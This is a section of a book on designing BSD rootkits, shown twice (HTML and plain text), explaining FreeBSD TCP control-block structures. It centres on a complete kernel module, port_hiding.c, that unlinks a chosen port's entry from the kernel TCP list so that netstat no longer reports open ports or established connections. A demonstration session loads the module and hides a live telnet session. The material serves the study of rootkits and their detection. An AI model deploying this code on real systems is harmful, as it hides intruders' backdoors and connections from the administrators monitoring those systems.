<div class="titlepage"><div><div><h1 class="title">Hiding an Open TCP-based Port</h1></div></div></div><p>Because
 no book about rootkits is complete without a discussion of how to hide 
an open TCP-based port, which indirectly hides an established TCP-based 
connection, I'll show an example here using DKOM. First, though, we need
 some background information on Internet protocol data structures.<a id="IDX-CHP-3-0232" class="indexterm"></a><a id="IDX-CHP-3-0233" class="indexterm"></a><a id="IDX-CHP-3-0234" class="indexterm"></a><a id="IDX-CHP-3-0235" class="indexterm"></a><a id="IDX-CHP-3-0236" class="indexterm"></a><a id="IDX-CHP-3-0237" class="indexterm"></a></p><div class="sect2" title="The inpcb Structure"><div class="titlepage"><div><div><h2 class="title"><a id="the_inpcb_structure"></a>The inpcb Structure</h2></div></div></div><p>For each TCP- or UDP-based socket, an <code class="literal">inpcb</code> structure, which is known as an <span class="emphasis"><em>Internet protocol control block</em></span>,
 is created to hold internetworking data such as network addresses, port
 numbers, routing information, and so on (McKusick and Neville-Neil, 
2004). This structure is defined in the <code class="literal">&lt;netinet/in_pcb.h&gt;</code> header. The following list describes the fields in <code class="literal">struct inpcb</code> that you'll need to understand in order to hide an open TCP-based port.<a id="IDX-CHP-3-0238" class="indexterm"></a><a id="IDX-CHP-3-0239" class="indexterm"></a></p><div class="note" title="Note"><h3 class="title">Note</h3><p>As before, you can skip over this list on your first reading and return to it when you deal with some real C code.</p></div><div class="variablelist"><dl><dt><span class="term"><strong class="userinput"><code>LIST_ENTRY(inpcb) inp_list;</code></strong></span></dt><dd><p>This field contains the linkage pointers that are associated with the <code class="literal">inpcb</code> structure, which is stored on the <code class="literal">tcbinfo.listhead</code> list (discussed in <a class="xref" href="https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch03s06.html#the_tcbinfo.listhead_list" title="The tcbinfo.listhead List">The tcbinfo.listhead List</a>). This field is referenced during insertion, removal, and traversal of this list.</p></dd><dt><span class="term"><strong class="userinput"><code>struct in_conninfo inp_inc;</code></strong></span></dt><dd><p>This
 structure maintains the socket pair 4-tuple in an established 
connection; that is, the local IP address, local port, foreign IP 
address, and foreign port. The definition of <code class="literal">struct in_conninfo</code> can be found in the <code class="literal">&lt;netinet/in_pcb.h&gt;</code> header as follows:</p><a id="I_programlisting3_d1e4245"></a><pre class="programlisting">struct in_conninfo {
        u_int8_t        inc_flags;
        u_int8_t        inc_len;
        u_int16_t       inc_pad;
        /* protocol dependent part */
        struct  in_endpoints inc_ie;
};
</pre>

Within an in_conninfo structure, the socket pair 4-tuple is stored in the last member, inc_ie. This can be verified by looking up the definition of struct in_endpoints in the <netinet/in_pcb.h> header as follows:
--


<a id="I_programlisting3_d1e4262"></a><pre class="programlisting">struct in_endpoints {
        u_int16_t       ie_fport;               /* foreign port */
        u_int16_t       ie_lport;               /* local port */
        /* protocol dependent part, local and foreign addr */
        union {
                /* foreign host table entry */
                struct  in_addr_4in6 ie46_foreign;
                struct  in6_addr ie6_foreign;
        } ie_dependfaddr;
        union {
                /* local host table entry */
                struct  in_addr_4in6 ie46_local;
                struct  in6_addr ie6_local;
        } ie_dependladdr;
#define ie_faddr        ie_dependfaddr.ie46_foreign.ia46_addr4
#define ie_laddr        ie_dependladdr.ie46_local.ia46_addr4
#define ie6_faddr       ie_dependfaddr.ie6_foreign
#define ie6_laddr       ie_dependladdr.ie6_local
};
</pre></dd><dt><span class="term"><strong class="userinput"><code>u_char inp_vflag;</code></strong></span></dt><dd><p>This field identifies the IP version in use as well as the IP flags that are set on the <code class="literal">inpcb</code> structure. All the flags are defined in the <code class="literal">&lt;netinet/in_pcb.h&gt;</code> header.</p></dd><dt><span class="term"><strong class="userinput"><code>struct mtx inp_mtx;</code></strong></span></dt><dd><p>This is the resource access control associated with the <code class="literal">inpcb</code> structure. The header file <code class="literal">&lt;netinet/in_pcb.h&gt;</code> defines two macros, <code class="literal">INP_LOCK</code> and <code class="literal">INP_UNLOCK</code>, that conveniently acquire and release this lock.</p><a id="I_programlisting3_d1e4296"></a><pre class="programlisting">#define INP_LOCK(inp)           mtx_lock(&amp;(inp)-&gt;inp_mtx)
#define INP_UNLOCK(inp)         mtx_unlock(&amp;(inp)-&gt;inp_mtx)
</pre></dd></dl></div></div><div class="sect2" title="The tcbinfo.listhead List"><div class="titlepage"><div><div><h2 class="title"><a id="the_tcbinfo.listhead_list"></a>The tcbinfo.listhead List</h2></div></div></div><p><code class="literal">inpcb</code>
 structures associated with TCP-based sockets are maintained on a 
doubly-linked list private to the TCP protocol module. This list is 
contained within <code class="literal">tcbinfo</code>, which is defined in the <code class="literal">&lt;netinet/tcp_var.h&gt;</code> header as follows:<a id="IDX-CHP-3-0240" class="indexterm"></a><a id="IDX-CHP-3-0241" class="indexterm"></a><a id="IDX-CHP-3-0242" class="indexterm"></a><a id="IDX-CHP-3-0243" class="indexterm"></a><a id="IDX-CHP-3-0244" class="indexterm"></a><a id="IDX-CHP-3-0245" class="indexterm"></a><a id="IDX-CHP-3-0246" class="indexterm"></a></p><a id="I_programlisting3_d1e4366"></a><pre class="programlisting">extern  struct inpcbinfo tcbinfo;
</pre><p>As you can see, <code class="literal">tcbinfo</code> is declared as of type <code class="literal">struct inpcbinfo</code>, which is defined in the <code class="literal">&lt;netinet/in_pcb.h&gt;</code> header. Before I go further, let me describe the fields of <code class="literal">struct inpcbinfo</code> that you'll need to understand in order to hide an open TCP-based port.</p><div class="variablelist"><dl><dt><span class="term"><strong class="userinput"><code>struct inpcbhead *listhead;</code></strong></span></dt><dd><p>Within <code class="literal">tcbinfo</code>, this field maintains the list of <code class="literal">inpcb</code> structures associated with TCP-based sockets. This can be verified by looking up the definition of <code class="literal">struct inpcbhead</code> in the <code class="literal">&lt;netinet/in_pcb.h&gt;</code> header.</p><a id="I_programlisting3_d1e4402"></a><pre class="programlisting">LIST_HEAD(inpcbhead, inpcb);
</pre></dd><dt><span class="term"><strong class="userinput"><code>struct mtx ipi_mtx;</code></strong></span></dt><dd><p>This is the resource access control associated with the <code class="literal">inpcbinfo</code> structure. The header file <code class="literal">&lt;netinet/in_pcb.h&gt;</code> defines four macros for conveniently acquiring and releasing this lock; you'll make use of the following two:<a id="IDX-CHP-3-0247" class="indexterm"></a></p><a id="I_programlisting3_d1e4422"></a><pre class="programlisting">#define INP_INFO_WLOCK(ipi)     mtx_lock(&amp;(ipi)-&gt;ipi_mtx)
#define INP_INFO_WUNLOCK(ipi)   mtx_unlock(&amp;(ipi)-&gt;ipi_mtx)
</pre></dd></dl></div></div><div class="sect2" title="Example"><div class="titlepage"><div><div><h2 class="title"><a id="example-id4"></a>Example</h2></div></div></div><p>At this point, it should come as no surprise that you can hide an open TCP-based port by simply removing its <code class="literal">inpcb</code> structure from <code class="literal">tcbinfo.listhead</code>.
 Listing 3-3 is a system call module designed to do just that. The 
system call is invoked with one argument: an integer containing the 
local port to be hidden.<a id="IDX-CHP-3-0248" class="indexterm"></a><a id="IDX-CHP-3-0249" class="indexterm"></a></p><a id="I_programlisting3_d1e4455"></a><pre class="programlisting">#include &lt;sys/types.h&gt;
#include &lt;sys/param.h&gt;
#include &lt;sys/proc.h&gt;
#include &lt;sys/module.h&gt;
#include &lt;sys/sysent.h&gt;
#include &lt;sys/kernel.h&gt;
#include &lt;sys/systm.h&gt;
#include &lt;sys/queue.h&gt;
#include &lt;sys/socket.h&gt;

#include &lt;net/if.h&gt;
#include &lt;netinet/in.h&gt;
#include &lt;netinet/in_pcb.h&gt;
#include &lt;netinet/ip_var.h&gt;
#include &lt;netinet/tcp_var.h&gt;

struct port_hiding_args {
        u_int16_t lport;        /* local port */
};

/* System call to hide an open port. */
static int
port_hiding(struct thread *td, void *syscall_args)
{
        struct port_hiding_args *uap;
        uap = (struct port_hiding_args *)syscall_args;

        struct inpcb *inpb;

        INP_INFO_WLOCK(&amp;tcbinfo);

        /* Iterate through the TCP-based inpcb list. */
        LIST_FOREACH(inpb, tcbinfo.listhead, inp_list) {
                ❶if (inpb-&gt;inp_vflag &amp; INP_TIMEWAIT)
                        continue;

                INP_LOCK(inpb);

                /* Do we want to hide this local open port? */
                ❷if (uap-&gt;lport == ntohs(inpb-&gt;inp_inc.inc_ie.ie_lport))
                        LIST_REMOVE(inpb, inp_list);

                INP_UNLOCK(inpb);

        }

        INP_INFO_WUNLOCK(&amp;tcbinfo);

        return(0);

}

/* The sysent for the new system call. */
static struct sysent port_hiding_sysent = {
        1,                      /* number of arguments */
        port_hiding             /* implementing function */
};

/* The offset in sysent[] where the system call is to be allocated. */
static int offset = NO_SYSCALL;

/* The function called at load/unload. */
static int
load(struct module *module, int cmd, void *arg)
{
        int error = 0;

        switch (cmd) {
        case MOD_LOAD:
                uprintf("System call loaded at offset %d.\n", offset);
                break;

        case MOD_UNLOAD:
                uprintf("System call unloaded from offset %d.\n", offset);
                break;

        default:
                error = EOPNOTSUPP;
                break;

        }

        return(error);

}

SYSCALL_MODULE(port_hiding, &amp;offset, &amp;port_hiding_sysent, load, NULL);
</pre><p><span class="emphasis"><em>Listing 3-3: port_hiding.c</em></span></p><p>An interesting detail about this code is that prior to ❷ the port number comparison, I ❶ examine each <code class="literal">inpcb</code> structure's <code class="literal">inp_vflag</code> member. If the <code class="literal">inpcb</code> is found to be in the 2MSL wait state, I skip over it.<sup>[<a id="CHP-3-FN-2" href="https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch03s06.html#ftn.CHP-3-FN-2" class="footnote">2</a>]</sup> What's the point of hiding a port that's about to close?</p><p>In the following output, I <code class="literal">telnet(1)</code> into a remote machine and then invoke <code class="literal">port_hiding</code> to hide the session:</p><a id="I_programlisting3_d1e4485"></a><pre class="programlisting">$ <strong class="userinput"><code>telnet 192.168.123.107</code></strong>
Trying 192.168.123.107...
Connected to 192.168.123.107.
Escape character is '^]'.
Trying SRA secure login:
User (ghost):
Password:
[ SRA accepts you ]

FreeBSD/i386 (alpha) (ttyp0)

Last login: Mon Mar 5 09:55:50 on ttyv1

$ <strong class="userinput"><code>sudo kldload ./port_hiding.ko</code></strong>
System call loaded at offset 210.
$ <strong class="userinput"><code>netstat -anp tcp</code></strong>
Active Internet connections (including servers)
Proto Recv-Q Send-Q  Local Address          Foreign Address       (state)
tcp4       0      0  192.168.123.107.23     192.168.123.153.61141 ESTABLISHED
tcp4       0      0  *.23                   *.*                   LISTEN
tcp4       0      0  127.0.0.1.25           *.*                   LISTEN
$ <strong class="userinput"><code>perl -e 'syscall(210, 23);'</code></strong>
$ <strong class="userinput"><code>netstat -anp tcp</code></strong>
Active Internet connections (including servers)
Proto Recv-Q Send-Q  Local Address          Foreign Address       (state)
tcp4       0      0  127.0.0.1.25           *.*                   LISTEN
</pre><p>Notice how <code class="literal">port_hiding</code> hid the local telnet server as well as the connection. To change this behavior, simply rewrite <code class="literal">port_hiding</code> to require two arguments: a local port and a local address.</p></div><div class="footnotes"><br><hr><div class="footnote"><p><sup>[<a id="ftn.CHP-3-FN-2" href="https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch03s06.html#CHP-3-FN-2" class="para">2</a>] </sup><sup>2</sup>
 When a TCP connection performs an active close and sends the final ACK,
 the connection is put into the 2MSL wait state for twice the maximum 
segment lifetime. This lets the TCP connection resend the final ACK in 
case the first one was lost.</p></div></div>Hiding an Open TCP-based Port

Because no book about rootkits is complete without a discussion of how to hide an open TCP-based port, which indirectly hides an established TCP-based connection, I'll show an example here using DKOM. First, though, we need some background information on Internet protocol data structures.
The inpcb Structure

For each TCP- or UDP-based socket, an inpcb structure, which is known as an Internet protocol control block, is created to hold internetworking data such as network addresses, port numbers, routing information, and so on (McKusick and Neville-Neil, 2004). This structure is defined in the <netinet/in_pcb.h> header. The following list describes the fields in struct inpcb that you'll need to understand in order to hide an open TCP-based port.
Note

As before, you can skip over this list on your first reading and return to it when you deal with some real C code.

LIST_ENTRY(inpcb) inp_list;

    This field contains the linkage pointers that are associated with the inpcb structure, which is stored on the tcbinfo.listhead list (discussed in [The tcbinfo.listhead List](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch03s06.html#the_tcbinfo.listhead_list)). This field is referenced during insertion, removal, and traversal of this list.
struct in_conninfo inp_inc;

    This structure maintains the socket pair 4-tuple in an established connection; that is, the local IP address, local port, foreign IP address, and foreign port. The definition of struct in_conninfo can be found in the <netinet/in_pcb.h> header as follows:

    struct in_conninfo {
            u_int8_t        inc_flags;
            u_int8_t        inc_len;
            u_int16_t       inc_pad;
            /* protocol dependent part */
            struct  in_endpoints inc_ie;
    };

    Within an in_conninfo structure, the socket pair 4-tuple is stored in the last member, inc_ie. This can be verified by looking up the definition of struct in_endpoints in the <netinet/in_pcb.h> header as follows:

    struct in_endpoints {
            u_int16_t       ie_fport;               /* foreign port */
            u_int16_t       ie_lport;               /* local port */
            /* protocol dependent part, local and foreign addr */
            union {
                    /* foreign host table entry */
                    struct  in_addr_4in6 ie46_foreign;
                    struct  in6_addr ie6_foreign;
            } ie_dependfaddr;
            union {
                    /* local host table entry */
                    struct  in_addr_4in6 ie46_local;
                    struct  in6_addr ie6_local;
            } ie_dependladdr;
    #define ie_faddr        ie_dependfaddr.ie46_foreign.ia46_addr4
    #define ie_laddr        ie_dependladdr.ie46_local.ia46_addr4
    #define ie6_faddr       ie_dependfaddr.ie6_foreign
    #define ie6_laddr       ie_dependladdr.ie6_local
    };

u_char inp_vflag;

    This field identifies the IP version in use as well as the IP flags that are set on the inpcb structure. All the flags are defined in the <netinet/in_pcb.h> header.
struct mtx inp_mtx;

    This is the resource access control associated with the inpcb structure. The header file <netinet/in_pcb.h> defines two macros, INP_LOCK and INP_UNLOCK, that conveniently acquire and release this lock.

    #define INP_LOCK(inp)           mtx_lock(&(inp)->inp_mtx)
    #define INP_UNLOCK(inp)         mtx_unlock(&(inp)->inp_mtx)

The tcbinfo.listhead List

inpcb structures associated with TCP-based sockets are maintained on a doubly-linked list private to the TCP protocol module. This list is contained within tcbinfo, which is defined in the <netinet/tcp_var.h> header as follows:

extern  struct inpcbinfo tcbinfo;

As you can see, tcbinfo is declared as of type struct inpcbinfo, which is defined in the <netinet/in_pcb.h> header. Before I go further, let me describe the fields of struct inpcbinfo that you'll need to understand in order to hide an open TCP-based port.

struct inpcbhead *listhead;

    Within tcbinfo, this field maintains the list of inpcb structures associated with TCP-based sockets. This can be verified by looking up the definition of struct inpcbhead in the <netinet/in_pcb.h> header.

    LIST_HEAD(inpcbhead, inpcb);

struct mtx ipi_mtx;

    This is the resource access control associated with the inpcbinfo structure. The header file <netinet/in_pcb.h> defines four macros for conveniently acquiring and releasing this lock; you'll make use of the following two:

    #define INP_INFO_WLOCK(ipi)     mtx_lock(&(ipi)->ipi_mtx)
    #define INP_INFO_WUNLOCK(ipi)   mtx_unlock(&(ipi)->ipi_mtx)

Example

At this point, it should come as no surprise that you can hide an open TCP-based port by simply removing its inpcb structure from tcbinfo.listhead. Listing 3-3 is a system call module designed to do just that. The system call is invoked with one argument: an integer containing the local port to be hidden.

#include <sys/types.h>
#include <sys/param.h>
#include <sys/proc.h>
#include <sys/module.h>
#include <sys/sysent.h>
#include <sys/kernel.h>
#include <sys/systm.h>
#include <sys/queue.h>
#include <sys/socket.h>

#include <net/if.h>
#include <netinet/in.h>
#include <netinet/in_pcb.h>
#include <netinet/ip_var.h>
#include <netinet/tcp_var.h>

struct port_hiding_args {
        u_int16_t lport;        /* local port */
};

/* System call to hide an open port. */
static int
port_hiding(struct thread *td, void *syscall_args)
{
        struct port_hiding_args *uap;
        uap = (struct port_hiding_args *)syscall_args;

        struct inpcb *inpb;

        INP_INFO_WLOCK(&tcbinfo);

        /* Iterate through the TCP-based inpcb list. */
        LIST_FOREACH(inpb, tcbinfo.listhead, inp_list) {
                ❶if (inpb->inp_vflag & INP_TIMEWAIT)
                        continue;

                INP_LOCK(inpb);

                /* Do we want to hide this local open port? */
                ❷if (uap->lport == ntohs(inpb->inp_inc.inc_ie.ie_lport))
                        LIST_REMOVE(inpb, inp_list);

                INP_UNLOCK(inpb);

        }

        INP_INFO_WUNLOCK(&tcbinfo);

        return(0);

}

/* The sysent for the new system call. */
static struct sysent port_hiding_sysent = {
        1,                      /* number of arguments */
        port_hiding             /* implementing function */
};

/* The offset in sysent[] where the system call is to be allocated. */
static int offset = NO_SYSCALL;

/* The function called at load/unload. */
static int
load(struct module *module, int cmd, void *arg)
{
        int error = 0;

        switch (cmd) {
        case MOD_LOAD:
                uprintf("System call loaded at offset %d.\n", offset);
                break;

        case MOD_UNLOAD:
                uprintf("System call unloaded from offset %d.\n", offset);
                break;

        default:
                error = EOPNOTSUPP;
                break;

        }

        return(error);

}

SYSCALL_MODULE(port_hiding, &offset, &port_hiding_sysent, load, NULL);

Listing 3-3: port_hiding.c

An interesting detail about this code is that prior to ❷ the port number comparison, I ❶ examine each inpcb structure's inp_vflag member. If the inpcb is found to be in the 2MSL wait state, I skip over it.[[2](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch03s06.html#ftn.CHP-3-FN-2)] What's the point of hiding a port that's about to close?

In the following output, I telnet(1) into a remote machine and then invoke port_hiding to hide the session:

$ telnet 192.168.123.107
Trying 192.168.123.107...
Connected to 192.168.123.107.
Escape character is '^]'.
Trying SRA secure login:
User (ghost):
Password:
[ SRA accepts you ]

FreeBSD/i386 (alpha) (ttyp0)

Last login: Mon Mar 5 09:55:50 on ttyv1

$ sudo kldload ./port_hiding.ko
System call loaded at offset 210.
$ netstat -anp tcp
Active Internet connections (including servers)
Proto Recv-Q Send-Q  Local Address          Foreign Address       (state)
tcp4       0      0  192.168.123.107.23     192.168.123.153.61141 ESTABLISHED
tcp4       0      0  *.23                   *.*                   LISTEN
tcp4       0      0  127.0.0.1.25           *.*                   LISTEN
$ perl -e 'syscall(210, 23);'
$ netstat -anp tcp
Active Internet connections (including servers)
Proto Recv-Q Send-Q  Local Address          Foreign Address       (state)
tcp4       0      0  127.0.0.1.25           *.*                   LISTEN

Notice how port_hiding hid the local telnet server as well as the connection. To change this behavior, simply rewrite port_hiding to require two arguments: a local port and a local address.

[[2](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch03s06.html#CHP-3-FN-2)] 2 When a TCP connection performs an active close and sends the final ACK, the connection is put into the 2MSL wait state for twice the maximum segment lifetime. This lets the TCP connection resend the final ACK in case the first one was lost.